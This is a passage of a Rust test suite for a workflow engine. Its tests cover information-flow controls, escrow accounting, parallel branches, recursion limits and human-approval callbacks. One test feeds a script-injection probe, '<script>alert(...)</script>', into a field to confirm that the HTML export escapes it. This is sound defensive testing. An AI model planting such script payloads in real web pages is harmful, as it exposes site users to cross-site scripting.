- `gstin_masker`: url https://sandbox.local/masker.wasm, downgrades PRIVATE -> INTERNAL, allowed_output_schema {"masked_gstin": "string"}

## Steps

1. [Mask](https://sandbox.local/masker.wasm)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { vendor_gstin: $.vendor_gstin }
   - outputs: { masked_gstin: $.masked }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("vendor_gstin", json!("27AAPFU0939F1ZV"))]),
        "run-schema",
        1_000,
    )
    .unwrap();
    engine.step(&mut doc, 1_100).unwrap();

    match engine.complete_step(&mut doc, &coord("1"), json!({"masked": 42}), 1.0, 1_200) {
        Err(KernelError::SanitizerSchema { name, detail }) => {
            assert_eq!(name, "gstin_masker");
            assert!(detail.contains("masked_gstin"));
        }
        other => panic!("expected SanitizerSchema, got {other:?}"),
    }
    assert!(
        !doc.fields.contains_key("masked_gstin"),
        "a refused sanitizer writes nothing"
    );
}

// ================================================= 20. taint inheritance

#[test]
fn ifc_automatic_taint_inheritance_prevents_summary_laundering() {
    let chain = r#"---
htn_type: procedure
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 10
---
# Launder

## Inputs

- `vendor_gstin`: string (sensitivity: PRIVATE)

## Steps

1. [Summarise](https://sandbox.local/summarise)
   - max_cost_inr: 1
   - inputs: { vendor_gstin: $.vendor_gstin }
   - outputs: { summary: $.text }

2. [Publish](https://api.example/publish)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { summary: $.summary }
   - outputs: { published: $.ok }
"#;

    match parse_procedure(chain).and_then(|wf| {
        Engine::init(&wf, None, IndexMap::new(), "run-launder", 1_000).map(|_| ())
    }) {
        Err(KernelError::PrivacyViolation { coord, .. }) => assert_eq!(coord, "2"),
        other => panic!("expected PrivacyViolation on step 2, got {other:?}"),
    }

    // And at run time the summary really is Private, not whatever the author called it.
    let single = chain.replace(
        r#"2. [Publish](https://api.example/publish)
   - trust: PinnedDomain
   - max_cost_inr: 1
   - inputs: { summary: $.summary }
   - outputs: { published: $.ok }
"#,
        "",
    );
    let procedure = parse_procedure(&single).unwrap();
    let (mut engine, mut doc) = Engine::init(
        &procedure,
        None,
        inputs(&[("vendor_gstin", json!("27AAPFU0939F1ZV"))]),
        "run-launder-2",
        1_000,
    )
    .unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"text": "the vendor is registered"}), 1.0, 1_200)
        .unwrap();
    assert_eq!(doc.fields["summary"].sensitivity, Sensitivity::Private);
}

// ====================================================== 21. rule of two

#[test]
fn ifc_enforces_rule_of_two_violation() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: PINNED_DOMAIN
max_cost_inr: 10
---
# Mask and publish in one step

## Inputs

- `vendor_gstin`: string (sensitivity: PRIVATE)

## Sanitizers

- `masker`: url https://sandbox.local/masker.wasm, downgrades PRIVATE -> INTERNAL, allowed_output_schema {"masked": "string"}

## Steps

1. [Mask and publish](https://sandbox.local/masker.wasm)
   - trust: PinnedDomain
   - commit: true
   - max_cost_inr: 1
   - inputs: { vendor_gstin: $.vendor_gstin }
   - outputs: { masked: $.masked }
"#,
    )
    .unwrap();

    match Engine::init(&procedure, None, IndexMap::new(), "run-rot", 1_000) {
        Err(KernelError::RuleOfTwoViolation { coord, .. }) => assert_eq!(coord, "1"),
        other => panic!("expected RuleOfTwoViolation, got {other:?}"),
    }
}

// ================================================= 22. parallel merge

#[test]
fn parallel_branches_merge_disjoint_outputs_successfully() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Fan out

## Steps

1. [Plan](https://sandbox.local/plan)
   - max_cost_inr: 1
   - outputs: { plan: $.plan }

1a. [Left](https://sandbox.local/left)
   - inputs: { plan: $.plan }
   - max_cost_inr: 1
   - outputs: { left: $.v }

1b. [Right](https://sandbox.local/right)
   - inputs: { plan: $.plan }
   - max_cost_inr: 1
   - outputs: { right: $.v }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-par", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"plan": "p"}), 1.0, 1_200)
        .unwrap();

    match engine.step(&mut doc, 1_300).unwrap() {
        KernelAction::InvokeParallelBatch { steps } => {
            let ids: Vec<String> = steps.iter().map(|s| s.coord.raw_id.clone()).collect();
            assert_eq!(ids, vec!["1a", "1b"]);
            assert_eq!(steps[0].inputs.get("plan"), Some(&json!("p")));
        }
        other => panic!("expected a parallel batch, got {other:?}"),
    }

    engine
        .complete_parallel_batch(
            &mut doc,
            vec![
                (coord("1a"), json!({"v": 1}), 0.5),
                (coord("1b"), json!({"v": 2}), 0.5),
            ],
            1_400,
        )
        .unwrap();

    assert_eq!(doc.fields["left"].value, json!(1));
    assert_eq!(doc.fields["right"].value, json!(2));
    assert!(matches!(doc.steps[&coord("1a")].status, StepStatus::Done { .. }));
    assert!(matches!(doc.steps[&coord("1b")].status, StepStatus::Done { .. }));
}

// ============================================== 23. parallel write conflict

#[test]
fn parallel_branches_fail_on_overlapping_key_write_conflict() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Collide

## Steps

1. [Plan](https://sandbox.local/plan)
   - max_cost_inr: 1
   - outputs: { plan: $.plan }

1a. [Left](https://sandbox.local/left)
   - inputs: { plan: $.plan }
   - max_cost_inr: 1
   - outputs: { shared: $.v }

1b. [Right](https://sandbox.local/right)
   - inputs: { plan: $.plan }
   - max_cost_inr: 1
   - outputs: { shared: $.v }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-conflict", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"plan": "p"}), 1.0, 1_200)
        .unwrap();
    engine.step(&mut doc, 1_300).unwrap();

    match engine.complete_parallel_batch(
        &mut doc,
        vec![
            (coord("1a"), json!({"v": 1}), 0.0),
            (coord("1b"), json!({"v": 2}), 0.0),
        ],
        1_400,
    ) {
        Err(KernelError::ParallelWriteConflict { key, a, b }) => {
            assert_eq!(key, "shared");
            assert_eq!((a.as_str(), b.as_str()), ("1a", "1b"));
        }
        other => panic!("expected ParallelWriteConflict, got {other:?}"),
    }
    assert!(
        !doc.fields.contains_key("shared"),
        "a conflicting batch writes nothing at all"
    );
}

// ================================================== 24. recursive workflow

const P_CHILD: &str = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Child

## Steps

1. [Do the child work](https://sandbox.local/child)
   - max_cost_inr: 4
   - outputs: { child_value: $.v }
"#;

const P_PARENT: &str = r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 30
---
# Parent

## Steps

1. [Run the child](./child.procedure.md)
   - max_cost_inr: 10
   - outputs: { child_value: $.v }
"#;

#[test]
fn recursive_sub_procedure_and_sub_goal_execution_with_budget_slicing() {
    let parent = parse_procedure(P_PARENT).unwrap();
    let child = parse_procedure(P_CHILD).unwrap();

    let (mut engine, mut doc) = Engine::init(&parent, None, IndexMap::new(), "run-parent", 1_000).unwrap();

    let spawn = engine.step(&mut doc, 1_100).unwrap();
    let (depth, frame) = match spawn {
        KernelAction::SpawnSubWorkflow {
            depth,
            budget_frame,
            url,
            ..
        } => {
            assert_eq!(url, "./child.procedure.md");
            (depth, budget_frame)
        }
        other => panic!("expected SpawnSubWorkflow, got {other:?}"),
    };
    assert_eq!(depth, 1);
    assert_eq!(frame, "1");

    escrow::slice_sub_budget(&mut doc, "0", &frame, 10.0).unwrap();
    assert_eq!(escrow::available_inr(&doc, "0"), 10.0);

    let (mut child_engine, mut child_doc) = Engine::init_at(
        &child,
        None,
        IndexMap::new(),
        "run-child",
        depth,
        escrow::ROOT_FRAME,
        1_200,
    )
    .unwrap();
    assert_eq!(child_engine.depth, 1);
    child_engine.step(&mut child_doc, 1_300).unwrap();
    child_engine
        .complete_step(&mut child_doc, &coord("1"), json!({"v": 7}), 4.0, 1_400)
        .unwrap();

    assert_eq!(escrow::settled_inr(&child_doc), 4.0);
    assert_eq!(escrow::available_inr(&child_doc, escrow::ROOT_FRAME), 6.0);

    engine
        .complete_step(&mut doc, &coord("1"), json!({"v": 7}), 0.0, 1_500)
        .unwrap();
    assert_eq!(escrow::available_inr(&doc, "0"), 20.0);
}

// ===================================================== 25. recursion depth

#[test]
fn recursive_depth_cap_16_terminates_deterministically() {
    let parent = parse_procedure(P_PARENT).unwrap();
    let (mut engine, mut doc) =
        Engine::init_at(&parent, None, IndexMap::new(), "run-deep", 16, "0", 1_000).unwrap();

    match engine.step(&mut doc, 1_100) {
        Err(KernelError::RecursionDepth { depth, cap }) => {
            assert_eq!(depth, 17);
            assert_eq!(cap, 16);
        }
        other => panic!("expected RecursionDepth, got {other:?}"),
    }
}

// ============================================== 26. human suspend and resume

#[test]
fn human_202_suspend_and_signed_callback_resume() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Needs a person

## Steps

1. [Prepare](https://sandbox.local/prepare)
   - max_cost_inr: 1
   - outputs: { prepared: $.ok }

2. [Approve](htn://human/approve)
   - max_cost_inr: 1
   - inputs: { prepared: $.prepared }
   - outputs: { approved: $.ok }
"#,
    )
    .unwrap();

    let (mut engine, mut doc) = Engine::init(&procedure, None, IndexMap::new(), "run-human", 1_000).unwrap();
    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"ok": true}), 1.0, 1_200)
        .unwrap();

    let callback = match engine.step(&mut doc, 1_300).unwrap() {
        KernelAction::SuspendForHuman {
            coord,
            callback_id,
            prompt,
            expires_at_ms,
        } => {
            assert_eq!(coord.raw_id, "2");
            assert_eq!(prompt, "Approve");
            assert!(expires_at_ms.unwrap() > 1_300);
            assert_eq!(callback_id.len(), 64);
            callback_id
        }
        other => panic!("expected SuspendForHuman, got {other:?}"),
    };
    assert!(matches!(
        doc.steps[&coord("2")].status,
        StepStatus::Suspended { .. }
    ));

    match engine.resume_human(&mut doc, &coord("2"), "not-the-signature", json!({"ok": true}), 1_400) {
        Err(KernelError::IllegalTransition { coord, .. }) => assert_eq!(coord, "2"),
        other => panic!("expected IllegalTransition, got {other:?}"),
    }

    engine
        .resume_human(&mut doc, &coord("2"), &callback, json!({"ok": true}), 1_500)
        .unwrap();
    assert!(matches!(
        doc.steps[&coord("2")].status,
        StepStatus::Done { .. }
    ));
}

// ================================================ 27. two-phase commit

#[test]
fn two_phase_commit_queues_until_goal_verify_passes() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Stage then verify

## Steps

1. [Stage](https://sandbox.local/stage)
   - commit: true
   - max_cost_inr: 1
   - outputs: { staged: $.v }
"#,
    )
    .unwrap();
    let goal = parse_goal(
        r#"---
htn_type: goal
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Staged correctly

## Verify

1. [It was staged](https://sandbox.local/check)
   - assert: '$.staged == "x"'
   - max_cost_inr: 1
"#,
    )
    .unwrap();

    let (mut engine, mut doc) =
        Engine::init(&procedure, Some(&goal), IndexMap::new(), "run-2pc", 1_000).unwrap();

    engine.step(&mut doc, 1_100).unwrap();
    engine
        .complete_step(&mut doc, &coord("1"), json!({"v": "x"}), 1.0, 1_200)
        .unwrap();
    assert_eq!(doc.pending_commits.len(), 1, "queued, not flushed");
    assert_eq!(doc.status, "RUNNING");

    engine.step(&mut doc, 1_300).unwrap();
    engine
        .complete_step(&mut doc, &coord("verify.1"), json!({}), 0.0, 1_400)
        .unwrap();

    match engine.step(&mut doc, 1_500).unwrap() {
        KernelAction::FlushCommitsAndFinish { commits } => {
            assert_eq!(commits.len(), 1);
            assert_eq!(commits[0].step_coord.raw_id, "1");
        }
        other => panic!("expected FlushCommitsAndFinish, got {other:?}"),
    }
    assert!(doc.pending_commits.is_empty());
    // Phase one only: the money is released after the host has delivered the commit.
    assert_eq!(doc.status, "READY_FOR_COMMIT");
    let (net_margin_inr, dispute_window_hours) =
        engine.release_after_commit(&mut doc, 1_550).unwrap();
    assert_eq!(net_margin_inr, 9.0, "10 locked, 1 spent");
    assert_eq!(dispute_window_hours, 24);
    assert_eq!(doc.status, "VERIFIED");
    // A finished run stays finished.
    assert_eq!(engine.step(&mut doc, 1_600).unwrap(), KernelAction::Idle);
}

// ==================================================== 28. escrow arithmetic

#[test]
fn escrow_locks_settles_splits_royalties_and_refunds_on_rollback() {
    let mut doc = BlackboardDoc::new("run-escrow", "Escrow", "p.md", None);
    escrow::lock_run(&mut doc, 1_000.0, 0).unwrap();

    let one = coord("1");
    escrow::reserve_step(&mut doc, "0", &one, 300.0).unwrap();
    assert_eq!(escrow::available_inr(&doc, "0"), 700.0);
    escrow::settle_step(&mut doc, "0", &one, 250.0, "step:1").unwrap();
    assert_eq!(escrow::available_inr(&doc, "0"), 750.0);

    escrow::slice_sub_budget(&mut doc, "0", "1", 200.0).unwrap();
    assert_eq!(escrow::available_inr(&doc, "0"), 550.0);
    assert_eq!(escrow::available_inr(&doc, "1"), 200.0);

    // A hold above what is left is refused, and the refusal is deterministic.
    match escrow::reserve_step(&mut doc, "0", &coord("2"), 10_000.0) {
        Err(KernelError::BudgetExhausted { available, .. }) => assert_eq!(available, 550.0),
        other => panic!("expected BudgetExhausted, got {other:?}"),
    }

    let (net, window) = escrow::release_run(
        &mut doc,
        false,
        &[("alice".to_string(), 1.0), ("bob".to_string(), 3.0)],
        0,
    )
    .unwrap();
    assert_eq!(net, 750.0);
    assert_eq!(window, 24);

    let splits = doc
        .escrow_events
        .iter()
        .find_map(|event| match event {
            escrow::EscrowEvent::RunReleased {
                royalty_splits, ..
            } => Some(royalty_splits.clone()),
            _ => None,
        })
        .expect("released");
    assert_eq!(splits[0].amount_inr, 187.5);
    assert_eq!(splits[1].amount_inr, 562.5);

    // A human step, or a large run, buys a longer dispute window.
    let mut human_doc = BlackboardDoc::new("run-h", "H", "p.md", None);
    escrow::lock_run(&mut human_doc, 100.0, 0).unwrap();
    let (_, window) = escrow::release_run(&mut human_doc, true, &[], 0).unwrap();
    assert_eq!(window, 72);

    // Rollback refunds everything that was not spent.
    let mut failed = BlackboardDoc::new("run-r", "R", "p.md", None);
    escrow::lock_run(&mut failed, 500.0, 0).unwrap();
    escrow::reserve_step(&mut failed, "0", &one, 100.0).unwrap();
    escrow::settle_step(&mut failed, "0", &one, 40.0, "step:1").unwrap();
    let refund = escrow::rollback_and_refund(&mut failed, "step 2 failed", 0).unwrap();
    assert_eq!(refund, 460.0);
}

// ====================================================== 29. scoped projection

#[test]
fn scoped_view_keeps_the_allowlist_and_masks_private() {
    let mut doc = BlackboardDoc::new("run-view", "View", "p.md", None);
    doc.fields.insert(
        "public_total".into(),
        field(json!(10), Sensitivity::Public, "step:1", false),
    );
    doc.fields.insert(
        "internal_note".into(),
        field(json!("note"), Sensitivity::Internal, "step:1", false),
    );
    doc.fields.insert(
        "vendor_gstin".into(),
        field(json!("27AAPFU0939F1ZV"), Sensitivity::Private, "input", false),
    );

    let view = doc.render_scoped_view(
        &["public_total".to_string(), "vendor_gstin".to_string()],
        true,
    );
    assert!(view.fields.contains_key("public_total"));
    assert!(!view.fields.contains_key("internal_note"));
    assert_eq!(view.fields["vendor_gstin"].value, json!("[REDACTED]"));

    let unmasked = doc.render_scoped_view(&["vendor_gstin".to_string()], false);
    assert_eq!(unmasked.fields["vendor_gstin"].value, json!("27AAPFU0939F1ZV"));
}

// ================================================ 30. hostile field values

#[test]
fn workspace_html_survives_markup_and_control_characters() {
    let mut doc = BlackboardDoc::new("run-escape", "A <b>title</b> & more", "p.md", None);
    doc.fields.insert(
        "html".into(),
        field(
            json!("<script>alert(\"x\")</script> & 'quotes'"),
            Sensitivity::Internal,
            "step:1",
            false,
        ),
    );
    doc.fields.insert(
        "multiline".into(),
        field(json!("line one\nline two\ttabbed"), Sensitivity::Internal, "step:1", false),
    );
    doc.fields.insert(
        "typed".into(),
        field(json!({"n": 1.5, "ok": true, "none": null}), Sensitivity::Internal, "step:1", false),
    );

    let html = doc.to_html();
    assert!(!html.contains("<script>alert"), "markup is escaped");

    let back = BlackboardDoc::from_html(&html).unwrap();
    assert_eq!(back, doc);
    assert_eq!(back.fields["multiline"].value, json!("line one\nline two\ttabbed"));
    assert_eq!(back.fields["typed"].value, json!({"n": 1.5, "ok": true, "none": null}));
}

// ==================================================== 31. `after` override

#[test]
fn explicit_after_replaces_the_derived_edges() {
    let procedure = parse_procedure(
        r#"---
htn_type: procedure
trust_ceiling: SESSION_SANDBOX
max_cost_inr: 10
---
# Explicit edges

## Steps

1. [A](https://sandbox.local/a)
   - max_cost_inr: 1
   - outputs: { a: $.a }

2. [B](https://sandbox.local/b)
   - max_cost_inr: 1
   - outputs: { b: $.b }

3. [C](https://sandbox.local/c)
   - after: [1]
   - max_cost_inr: 1
   - outputs: { c: $.c }
"#,
    )
    .unwrap();

    assert_eq!(deps_of(&procedure, "3"), vec!["1"]);
}

// ====================================================== 32. `in` operator

#[test]
fn projection_in_operator_matches_membership() {
    let mut doc = BlackboardDoc::new("run-in", "In", "p.md", None);
    doc.fields.insert(
        "section".into(),
        field(json!("194C"), Sensitivity::Internal, "input", false),
    );
    let ctx = EvalCtx::from_doc(&doc, None);
    assert_eq!(
        projection::eval("$.section in ['194C', '194J']", &ctx).unwrap().value,
        json!(true)
    );
    assert_eq!(
        projection::eval("$.section in ['194A']", &ctx).unwrap().value,
        json!(false)
    );
}

// ========================================================== 33. MockHal

#[test]
fn mock_hal_scripts_responses_and_logs_calls() {
    let hal = MockHal::new();
    hal.script("url:https://api.example/invoice", json!({"ok": true}));
    hal.script("secret:stripe", json!("sk_test_123"));
    hal.script("mcp:fetch_invoice", json!({"id": "INV-1"}));

    let body = block_on(hal.fetch_url("https://api.example/invoice")).unwrap();
    assert_eq!(serde_json::from_slice::<Value>(&body).unwrap(), json!({"ok": true}));

    let secret = block_on(hal.inject_pinned_secret("stripe")).unwrap();
    assert_eq!(secret, "sk_test_123");

    let tool = block_on(hal.invoke_local_mcp("fetch_invoice", json!({}))).unwrap();
    assert_eq!(tool, json!({"id": "INV-1"}));

    assert!(block_on(hal.fetch_url("https://api.example/missing")).is_err());
    assert_eq!(hal.log().len(), 4);
    assert_eq!(hal.log()[0], "url:https://api.example/invoice");

    assert_eq!(hal.now_epoch_ms(), 1_000);
    hal.advance(500);
    assert_eq!(hal.now_epoch_ms(), 1_500);

    let saved = block_on(hal.save_workspace_html("<html></html>")).unwrap();
    assert!(saved.starts_with("memory://workspace/"));
}

// ================================================== 34. sync from edited HTML

#[test]
fn sync_from_edited_html_applies_only_changed_fields() {
    let mut doc = BlackboardDoc::new("run-sync", "Sync", "p.md", None);
    doc.fields.insert(
        "total".into(),
        field(json!(10), Sensitivity::Internal, "step:1", false),
    );
    doc.fields.insert(
        "other".into(),
        field(json!("keep"), Sensitivity::Internal, "step:1", false),
    );

    let edited = doc
        .to_html()
        .replace("value=\"10\" data-key=\"total\"", "value=\"11\" data-key=\"total\"");

    let changed = doc.sync_from_edited_html(&edited).unwrap();
    assert_eq!(changed, vec!["total".to_string()]);
    assert_eq!(doc.fields["total"].value, json!(11));
    assert!(doc.fields["total"].pinned);
    assert_eq!(doc.fields["other"].value, json!("keep"));
    assert_eq!(doc.revision, 2);
}
